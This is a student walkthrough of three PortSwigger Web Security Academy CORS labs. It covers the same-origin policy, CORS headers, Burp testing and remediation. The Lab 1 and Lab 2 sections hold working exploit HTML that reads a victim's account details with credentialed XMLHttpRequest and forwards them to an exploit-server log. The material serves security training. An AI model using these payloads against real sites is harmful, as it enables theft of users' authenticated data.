
# CORS (Cross-Origin Resource Sharing)
## Complete PortSwigger Student Walkthrough

**Platform:** PortSwigger Web Security Academy  
**Topic:** Cross-Origin Resource Sharing (CORS)  
**Labs:** 3  
**Level:** Beginner to Practitioner

---

# TABLE OF CONTENTS

1. CORS Fundamentals
2. Same-Origin Policy (SOP)
3. Understanding Origins
4. Important CORS Headers
5. How Credentialed Requests Work
6. CORS Preflight Requests
7. Common CORS Misconfigurations
8. Lab 1: CORS Vulnerability with Basic Origin Reflection
9. Lab 2: CORS Vulnerability with Trusted Null Origin
10. Lab 3: CORS Vulnerability with Trusted Insecure Protocols
11. Understanding XMLHttpRequest
12. Understanding the Complete Attack Chains
13. Burp Suite Testing
14. Common Mistakes
15. Security Remediation
16. Final Revision Notes

---

# 1. WHAT IS CORS?

CORS stands for **Cross-Origin Resource Sharing**.

It is a browser security mechanism that controls whether JavaScript running on one website can access responses from another website.

Normally, browsers enforce the Same-Origin Policy (SOP).

CORS allows websites to selectively relax this restriction.

### Example

Suppose we have two websites:

```text
Website A: https://example.com
Website B: https://api.example.com
```

JavaScript running on Website A wants to retrieve information from Website B.

The browser checks whether Website B permits Website A to access its response.

If the CORS policy allows it, JavaScript can read the response.

If not, the browser prevents JavaScript from accessing the response.

**Important:** CORS does not necessarily prevent a cross-origin request from being sent. It primarily controls whether browser JavaScript can access the response.

---

# 2. SAME-ORIGIN POLICY (SOP)

The Same-Origin Policy is a browser security restriction.

It prevents JavaScript from freely accessing information from other origins.

### Example

Website A:

```text
https://attacker.example
```

Website B:

```text
https://victim.example
```

JavaScript on Website A attempts to retrieve information from Website B:

```javascript
fetch("https://victim.example/accountDetails");
```

The browser checks the cross-origin response.

Without appropriate CORS permission, JavaScript cannot read the response.

### Why does SOP exist?

Imagine a user is logged into a banking website.

The user visits another website containing malicious JavaScript.

Without browser security restrictions, that JavaScript could potentially access sensitive information from the banking website.

SOP helps prevent this.

---

# 3. UNDERSTANDING ORIGINS

An origin consists of three components:

1. Protocol (scheme)
2. Domain (hostname)
3. Port

### Example

```text
https://example.com:443
```

| Component | Value |
|---|---|
| Protocol | HTTPS |
| Domain | example.com |
| Port | 443 |

Two URLs have the same origin only when all three components match.

### Examples

| URL 1 | URL 2 | Same Origin? |
|---|---|---|
| https://example.com | https://example.com | Yes |
| https://example.com | http://example.com | No |
| https://example.com | https://api.example.com | No |
| https://example.com:443 | https://example.com:443 | Yes |
| https://example.com | https://example.com:8080 | No |

**Remember:** HTTP and HTTPS are different origins.

Even when the domain is identical, changing the protocol changes the origin.

---

# 4. IMPORTANT CORS HEADERS

CORS uses HTTP request and response headers.

## 4.1 Origin

The Origin header identifies the origin making the cross-origin request.

Example:

```http
GET /accountDetails HTTP/1.1
Host: example.com
Origin: https://attacker.example
```

The server can use this header to decide whether the requesting origin should be trusted.

## 4.2 Access-Control-Allow-Origin

This response header identifies which origin can access the response.

Example:

```http
Access-Control-Allow-Origin: https://attacker.example
```

This allows JavaScript running on that origin to access the response, subject to other CORS requirements.

### Wildcard

```http
Access-Control-Allow-Origin: *
```

This allows any origin to access the response without credentialed CORS access.

The wildcard cannot be used for credentialed CORS requests.

## 4.3 Access-Control-Allow-Credentials

Example:

```http
Access-Control-Allow-Credentials: true
```

This tells the browser that the server permits credentialed cross-origin access.

The value must be exactly:

```text
true
```

## 4.4 Other important headers

| Header | Purpose |
|---|---|
| Origin | Identifies the requesting origin |
| Access-Control-Allow-Origin | Specifies an allowed origin |
| Access-Control-Allow-Credentials | Allows credentialed access |
| Access-Control-Allow-Methods | Specifies allowed HTTP methods |
| Access-Control-Allow-Headers | Specifies allowed request headers |
| Access-Control-Expose-Headers | Exposes additional response headers |
| Access-Control-Max-Age | Controls preflight caching |
| Access-Control-Request-Method | Indicates the intended method in a preflight |
| Access-Control-Request-Headers | Indicates intended headers in a preflight |

---

# 5. HOW CREDENTIALed REQUESTS WORK

Credentialed requests can include:

- Cookies
- HTTP authentication credentials
- Client certificates

For example, an application may use a session cookie to identify an authenticated user.

### XMLHttpRequest example

```javascript
var req = new XMLHttpRequest(); // Create an HTTP request object

req.open("GET", "https://example.com/accountDetails", true); // Prepare a GET request

req.withCredentials = true; // Tell the browser to include eligible credentials

req.send(); // Send the request
```

### What happens?

1. JavaScript creates an XMLHttpRequest object.
2. JavaScript sets withCredentials to true.
3. The browser includes eligible credentials.
4. The server receives the HTTP request.
5. The server returns appropriate CORS headers.
6. The browser checks the CORS policy.
7. JavaScript can read the response if the requirements are satisfied.

### Example request

```http
GET /accountDetails HTTP/2
Host: example.com
Origin: https://trusted.example
Cookie: session=ABC123
```

### Example response

```http
HTTP/2 200 OK
Access-Control-Allow-Origin: https://trusted.example
Access-Control-Allow-Credentials: true
Content-Type: application/json
```

### Important distinction

These two things are different:

**JavaScript property:**

```javascript
req.withCredentials = true;
```

**Server response header:**

```http
Access-Control-Allow-Credentials: true
```

The first tells the browser to include eligible credentials.

The second tells the browser that credentialed access is permitted.

The server does not directly receive the JavaScript property.

---

# 6. CORS PREFLIGHT REQUESTS

Some cross-origin requests require an additional browser request called a preflight request.

The browser sends an OPTIONS request before sending the actual request.

### Example request

```http
OPTIONS /accountDetails HTTP/1.1
Host: example.com
Origin: https://attacker.example
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: content-type
```

### Example response

```http
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://attacker.example
Access-Control-Allow-Methods: GET, POST, PUT
Access-Control-Allow-Headers: content-type
```

If the preflight succeeds, the browser can proceed with the actual request.

**Important:** Not every cross-origin request requires preflight. Simple requests can be sent without it.

---

# 7. COMMON CORS MISCONFIGURATIONS

CORS becomes dangerous when developers configure trust incorrectly.

Common problems include:

1. Trusting arbitrary origins.
2. Reflecting the supplied Origin header without validation.
3. Trusting the null origin.
4. Trusting insecure HTTP origins.
5. Using weak subdomain validation.
6. Allowing credentialed access to untrusted origins.

We will examine three real PortSwigger labs.

---

# 8. LAB 1: CORS VULNERABILITY WITH BASIC ORIGIN REFLECTION

**Difficulty:** Apprentice

**Official Lab:**

https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack

## 8.1 Understand the vulnerability

The application has an insecure CORS configuration.

It trusts all origins.

This means an attacker-controlled website may be able to retrieve sensitive information from the application using a victim's authenticated browser session.

The objective is to retrieve the administrator's API key and submit it to complete the lab.

## 8.2 Log in to the application

1. Open the lab.
2. Turn off Burp Intercept.
3. Log in using your supplied credentials.
4. Open the My account page.

Credentials:

```text
wiener:peter
```

## 8.3 Identify the account details request

Open Burp Suite HTTP history.

Find the request:

```http
GET /accountDetails HTTP/2
Host: LAB-ID.web-security-academy.net
```

The account details endpoint returns information about the authenticated user.

The response may contain an API key.

## 8.4 Test the CORS configuration

Send the request to Burp Repeater.

Add this request header:

```http
Origin: https://example.com
```

Send the request.

Inspect the response.

You should find:

```http
Access-Control-Allow-Origin: https://example.com
Access-Control-Allow-Credentials: true
```

### What does this mean?

1. The server receives the supplied Origin header.
2. The server reflects that origin in its response.
3. The server allows credentialed access.
4. An arbitrary external origin can potentially read authenticated responses.

This is the vulnerability.

## 8.5 Create the exploit

Open the Exploit Server.

Put the following HTML in the Body.

Replace YOUR-LAB-ID with your actual lab ID.

```html
<script>
var req = new XMLHttpRequest(); // Create an HTTP request object

req.onload = reqListener; // Run reqListener when the response arrives

req.open(
    'get',
    'https://YOUR-LAB-ID.web-security-academy.net/accountDetails',
    true
); // Prepare a GET request to the account details endpoint

req.withCredentials = true; // Include eligible victim credentials

req.send(); // Send the request

function reqListener() { // Execute when the response loads

    location = '/log?key=' + this.responseText; // Send the response to the exploit server log

} // End response handler
</script>
```

## 8.6 Understand the payload

### A. Create XMLHttpRequest

```javascript
var req = new XMLHttpRequest();
```

Creates an object for sending HTTP requests.

### B. Set the response handler

```javascript
req.onload = reqListener;
```

Runs the reqListener function when the response arrives.

### C. Target account details

```javascript
req.open(
    'get',
    'https://YOUR-LAB-ID.web-security-academy.net/accountDetails',
    true
);
```

Prepares a GET request to the account details endpoint.

### D. Include credentials

```javascript
req.withCredentials = true;
```

Tells the browser to include eligible credentials.

### E. Send the request

```javascript
req.send();
```

Sends the request.

### F. Forward the response

```javascript
location = '/log?key=' + this.responseText;
```

Navigates to the exploit server log endpoint with the response data.

## 8.7 Deliver the exploit

1. Click Store.
2. Click View exploit.
3. Confirm that your own account response appears in the exploit server log.
4. Return to the exploit server.
5. Click Deliver exploit to victim.
6. Open Access log.
7. Find the administrator's account details response.
8. Retrieve the API key.
9. Submit the API key to the lab.

The lab should now be solved.

## 8.8 Complete attack flow

```text
Attacker creates exploit page
          |
          v
Victim visits exploit page
          |
          v
JavaScript executes
          |
          v
XMLHttpRequest created
          |
          v
Request /accountDetails
          |
          v
Browser includes credentials
          |
          v
Server reflects arbitrary Origin
          |
          v
Server permits credentials
          |
          v
Browser allows response access
          |
          v
JavaScript reads account details
          |
          v
Response reaches exploit server
```

### Main lesson

Never blindly reflect the supplied Origin header.

Only allow explicitly trusted origins.

---

# 9. LAB 2: CORS VULNERABILITY WITH TRUSTED NULL ORIGIN

**Difficulty:** Apprentice

**Official Lab:**

https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack

## 9.1 Understand the vulnerability

This application trusts the special CORS origin value:

```http
Origin: null
```

The null origin can occur in certain browser contexts, including sandboxed documents.

If an application trusts null and also permits credentialed access, an attacker may be able to make authenticated cross-origin requests from a sandboxed document.

The objective is to retrieve the administrator's API key.

## 9.2 Log in

1. Open the lab.
2. Turn off Burp Intercept.
3. Log in using:

```text
wiener:peter
```

4. Open My account.

## 9.3 Find the account details request

In Burp HTTP history, locate:

```http
GET /accountDetails HTTP/2
Host: LAB-ID.web-security-academy.net
```

Send the request to Repeater.

## 9.4 Test the null origin

Add:

```http
Origin: null
```

Send the request.

Inspect the response.

You should find:

```http
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

### What does this mean?

The server trusts requests with a null origin.

It also permits credentialed access.

This creates an exploitable CORS configuration.

## 9.5 Why use a sandboxed iframe?

A sandboxed iframe can create an opaque origin.

For certain sandbox configurations, the browser serializes this origin as:

```text
null
```

This allows the browser to generate a request with:

```http
Origin: null
```

## 9.6 Create the exploit

Open the Exploit Server.

Put this HTML in the Body.

Replace the lab ID and exploit server ID.

```html
<iframe
    sandbox="allow-scripts allow-top-navigation allow-forms"
    srcdoc="
    <script>

    var req = new XMLHttpRequest(); // Create an HTTP request object

    req.onload = reqListener; // Handle the response when it arrives

    req.open(
        'get',
        'https://YOUR-LAB-ID.web-security-academy.net/accountDetails',
        true
    ); // Prepare a GET request to account details

    req.withCredentials = true; // Include eligible credentials

    req.send(); // Send the request

    function reqListener() {

        location =
        'https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/log?key='
        + encodeURIComponent(this.responseText); // Forward encoded response data

    }

    </script>
    ">
</iframe>
```

## 9.7 Understand the payload

### A. Create the iframe

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms">
```

Creates a sandboxed browsing context.

### B. Understand sandboxing

```html
sandbox="allow-scripts allow-top-navigation allow-forms"
```

- allow-scripts permits JavaScript execution.
- allow-top-navigation permits navigation of the top-level browsing context.
- allow-forms permits form submissions.

Importantly, the sandbox does not include allow-same-origin.

Therefore, the document receives an opaque origin.

The browser serializes that origin as null.

### C. Create XMLHttpRequest

```javascript
var req = new XMLHttpRequest();
```

Creates the request object.

### D. Set the response handler

```javascript
req.onload = reqListener;
```

Runs the function when the response arrives.

### E. Target account details

```javascript
req.open(
    'get',
    'https://YOUR-LAB-ID.web-security-academy.net/accountDetails',
    true
);
```

Prepares a GET request to the main website.

### F. Include credentials

```javascript
req.withCredentials = true;
```

Tells the browser to include eligible credentials.

### G. Send the request

```javascript
req.send();
```

Sends the request.

### H. Forward the response

```javascript
encodeURIComponent(this.responseText)
```

Encodes the response so it can safely be included in a URL.

The response is then sent to the exploit server.

## 9.8 Deliver the exploit

1. Click Store.
2. Click View exploit.
3. Confirm the exploit works with your own account.
4. Click Deliver exploit to victim.
5. Open Access log.
6. Retrieve the administrator's API key.
7. Submit the key to the lab.

The lab should now be solved.

## 9.9 Complete attack flow

```text
Attacker creates sandboxed iframe
             |
             v
Iframe executes JavaScript
             |
             v
Browser assigns opaque origin
             |
             v
Origin becomes null
             |
             v
XMLHttpRequest created
             |
             v
Request /accountDetails
             |
             v
Browser includes eligible credentials
             |
             v
Server trusts null origin
             |
             v
Server allows credentialed access
             |
             v
Browser permits response access
             |
             v
JavaScript reads account details
             |
             v
Response reaches exploit server
```

### Main lesson

Never whitelist null as a trusted origin without a strong and carefully evaluated reason.

Sandboxed documents and other browser contexts can produce null origins.

---

# 10. LAB 3: CORS VULNERABILITY WITH TRUSTED INSECURE PROTOCOLS

**Difficulty:** Practitioner

**Official Lab:**

https://portswigger.net/web-security/cors/lab-breaking-https-attack

## 10.1 Understand the vulnerability

The application has an insecure CORS configuration.

It trusts all subdomains regardless of their protocol.

For example:

```text
Main website:
https://LAB-ID.web-security-academy.net

Stock subdomain:
http://stock.LAB-ID.web-security-academy.net
```

Notice the difference:

- Main website uses HTTPS.
- Stock subdomain uses HTTP.

The main website trusts the stock subdomain.

However, the stock subdomain is vulnerable to reflected XSS.

This creates a dangerous combination:

```text
Trusted HTTP subdomain + Reflected XSS + Credentialed CORS
```

The objective is to retrieve the administrator's API key.

## 10.2 Log in

1. Open the lab.
2. Turn off Burp Intercept.
3. Log in using:

```text
wiener:peter
```

4. Open My account.

## 10.3 Identify the account details endpoint

Find the request in Burp HTTP history:

```http
GET /accountDetails HTTP/2
Host: LAB-ID.web-security-academy.net
```

This endpoint returns account information.

Inspect its response headers.

Look for:

```http
Access-Control-Allow-Origin
Access-Control-Allow-Credentials
```

## 10.4 Identify the stock subdomain

Open a product page.

Click Check stock.

Inspect the request in Burp.

You should find a request similar to:

```http
GET /?productId=1&storeId=1 HTTP/1.1
Host: stock.LAB-ID.web-security-academy.net
```

Notice that the stock subdomain uses HTTP.

This is important because the main application trusts subdomains without properly checking the protocol.

## 10.5 Identify reflected XSS

The stock application reflects the productId parameter.

The parameter is not properly handled.

This creates a reflected XSS vulnerability.

The important concept is that JavaScript executing on the stock subdomain runs under this origin:

```text
http://stock.LAB-ID.web-security-academy.net
```

The main application trusts that origin.

Therefore, JavaScript running there may be allowed to access credentialed responses from the main application.

## 10.6 Understand the XMLHttpRequest

The JavaScript creates a request object:

```javascript
var req = new XMLHttpRequest(); // Create an HTTP request object
```

It prepares a request to the main website:

```javascript
req.open(
    'GET',
    'https://LAB-ID.web-security-academy.net/accountDetails',
    true
); // Prepare a GET request to account details
```

Notice:

The request goes to the main website, not the stock subdomain.

## 10.7 Include credentials

```javascript
req.withCredentials = true; // Tell the browser to include eligible credentials
```

This tells the browser to include eligible credentials in the cross-origin request.

The browser may include the victim's session cookie, subject to cookie restrictions.

## 10.8 Process the response

```javascript
req.onload = function() { // Execute when the response arrives

    // Process the response here

};
```

The browser invokes this function when the request finishes.

If the CORS requirements are satisfied, JavaScript can read the response.

## 10.9 Forward the response

The script sends the retrieved response to the Exploit Server.

The important operation is:

```javascript
this.responseText
```

This contains the response body accessible to JavaScript.

The attack chain uses the exploit server to receive the administrator's account details.

## 10.10 Understand the complete attack

```text
Victim clicks exploit link
          |
          v
HTTP stock subdomain opens
          |
          v
Reflected XSS executes
          |
          v
JavaScript creates XMLHttpRequest
          |
          v
Requests /accountDetails
          |
          v
Browser includes eligible credentials
          |
          v
Main server receives Origin header
          |
          v
Main server trusts HTTP stock origin
          |
          v
Server returns CORS permission
          |
          v
Browser allows JavaScript to read response
          |
          v
JavaScript retrieves account details
          |
          v
Response reaches exploit server
```

## 10.11 Important technical distinction

The server does not directly see:

```javascript
req.withCredentials = true;
```

This is a browser-side JavaScript property.

Instead:

1. JavaScript sets withCredentials.
2. The browser processes the setting.
3. The browser includes eligible credentials.
4. The server receives the HTTP request.
5. The server responds with CORS headers.
6. The browser checks the response headers.
7. JavaScript can read the response if CORS permits it.

### Example request

```http
GET /accountDetails HTTP/2
Host: LAB-ID.web-security-academy.net
Origin: http://stock.LAB-ID.web-security-academy.net
Cookie: session=VICTIM-SESSION
```

### Example response

```http
HTTP/2 200 OK
Access-Control-Allow-Origin: http://stock.LAB-ID.web-security-academy.net
Access-Control-Allow-Credentials: true
```

### Main lesson

Trusting every subdomain without checking its protocol can create serious security problems.

An XSS vulnerability on a trusted HTTP subdomain may allow an attacker to access sensitive information from the HTTPS application.

**Official solution note:** PortSwigger's published lab page currently describes the vulnerability and hint but does not provide a complete official solution payload. The steps above explain the documented vulnerability and attack chain; they should not be mistaken for a verified copy-paste solution.

---

# 11. UNDERSTANDING XMLHttpRequest

XMLHttpRequest is a browser API used by JavaScript to send HTTP requests and process responses.

It is commonly used in CORS demonstrations.

### Complete basic structure

```javascript
var req = new XMLHttpRequest(); // Create an HTTP request object

req.onload = function() { // Run when the response arrives

    console.log(this.responseText); // Display the response body

}; // End response handler

req.open(
    'GET',
    'https://example.com/accountDetails',
    true
); // Prepare a GET request

req.withCredentials = true; // Include eligible credentials

req.send(); // Send the request
```

### Important properties and methods

| Code | Meaning |
|---|---|
| XMLHttpRequest() | Creates a request object |
| open() | Prepares a request |
| withCredentials | Controls credential inclusion |
| send() | Sends the request |
| onload | Runs when the request completes |
| responseText | Contains the response body |

---

# 12. HOW THE BROWSER AND SERVER INTERACT

This is one of the most important concepts in CORS.

### Step 1: JavaScript

```javascript
req.withCredentials = true;
```

The browser is told to include eligible credentials.

### Step 2: Browser sends request

```http
GET /accountDetails HTTP/2
Host: example.com
Origin: https://trusted.example
Cookie: session=ABC123
```

The server receives:

- Origin
- Cookie
- Requested resource
- Other normal HTTP request information

### Step 3: Server responds

```http
Access-Control-Allow-Origin: https://trusted.example
Access-Control-Allow-Credentials: true
```

### Step 4: Browser checks permission

The browser checks whether the response permits credentialed access.

If the requirements are satisfied, JavaScript can read the response.

### Remember

| Component | Responsible party |
|---|---|
| withCredentials | JavaScript/browser |
| Origin header | Browser sends it |
| Cookie header | Browser sends eligible cookies |
| Access-Control-Allow-Origin | Server |
| Access-Control-Allow-Credentials | Server |
| CORS enforcement | Browser |

---

# 13. TESTING CORS WITH BURP SUITE

Burp Suite helps identify CORS configuration problems.

### Step 1: Capture a request

Open the application and find an endpoint that returns account information.

Example:

```http
GET /accountDetails HTTP/2
Host: example.com
```

### Step 2: Send to Repeater

Right-click the request.

Select:

```text
Send to Repeater
```

### Step 3: Add an Origin header

For an authorized testing environment, use a controlled test origin.

```http
Origin: https://test.example
```

### Step 4: Inspect the response

Look for:

```http
Access-Control-Allow-Origin
Access-Control-Allow-Credentials
```

### Step 5: Interpret the result

| Result | Meaning |
|---|---|
| No ACAO header | No CORS permission for that origin |
| ACAO matches test origin | Server allows that origin |
| ACAO is * | Allows non-credentialed cross-origin response access |
| ACAC is true | Permits credentialed CORS access when other requirements are met |

**Important:** Burp Repeater does not enforce browser CORS rules.

A successful response in Repeater does not automatically prove that browser JavaScript can read it.

---

# 14. COMMON STUDENT MISTAKES

| Mistake | Correct understanding |
|---|---|
| CORS blocks every cross-origin request | CORS primarily controls browser JavaScript response access |
| Origin identifies the destination | Origin identifies the requesting origin |
| withCredentials is an HTTP header | It is a JavaScript property |
| withCredentials sets ACAC | The server sets ACAC |
| HTTP and HTTPS are the same origin | They are different origins |
| Every request requires OPTIONS | Only requests requiring preflight use it |
| Repeater enforces CORS | The browser enforces CORS |
| Wildcard ACAO supports credentials | Wildcard cannot authorize credentialed CORS |
| Null is always harmless | Null can be a trusted-origin misconfiguration |
| All subdomains are automatically safe | A vulnerable subdomain can compromise a trusted relationship |

---

# 15. SECURITY REMEDIATION

Developers should follow these practices:

1. Use an explicit allowlist of trusted origins.
2. Avoid reflecting arbitrary Origin headers.
3. Never trust insecure HTTP origins for sensitive applications.
4. Validate the complete origin, including protocol, hostname, and port.
5. Avoid allowing credentialed requests from unnecessary origins.
6. Protect trusted subdomains against XSS.
7. Use HTTPS throughout the application.
8. Avoid trusting user-controlled or abandoned subdomains.
9. Avoid whitelisting null without a strong reason.

### Secure response example

```http
Access-Control-Allow-Origin: https://trusted.example.com
Access-Control-Allow-Credentials: true
```

Only use this configuration when that exact origin genuinely requires credentialed access.

---

# 16. FINAL REVISION NOTES

## Three labs compared

| Lab | Main vulnerability | Important concept |
|---|---|---|
| Basic origin reflection | Arbitrary Origin reflection | Server trusts supplied Origin |
| Trusted null origin | Null origin whitelist | Sandboxed iframe produces null origin |
| Trusted insecure protocols | Insecure subdomain trust + XSS | HTTP subdomain is trusted by HTTPS application |

## Remember these five concepts

1. **SOP:** Restricts JavaScript from reading cross-origin responses.
2. **CORS:** Allows controlled cross-origin response access.
3. **Origin:** Identifies protocol, hostname, and port.
4. **withCredentials:** Tells the browser to include eligible credentials.
5. **ACAO + ACAC:** Server response headers used by the browser to determine whether credentialed cross-origin access is allowed.

## Most important takeaway

CORS is a browser-enforced security mechanism, not an authentication mechanism.

A server can authenticate a user using cookies while separately deciding which origins can read the authenticated response.

A weak CORS policy can expose sensitive authenticated information to an untrusted website.

---

# OFFICIAL PORTSWIGGER REFERENCES

1. Basic Origin Reflection:
   https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack

2. Trusted Null Origin:
   https://portswigger.net/web-security/cors/lab-null-origin-whitelisted-attack

3. Trusted Insecure Protocols:
   https://portswigger.net/web-security/cors/lab-breaking-https-attack

4. CORS Theory:
   https://portswigger.net/web-security/cors

---

**End of CORS Student Guide**
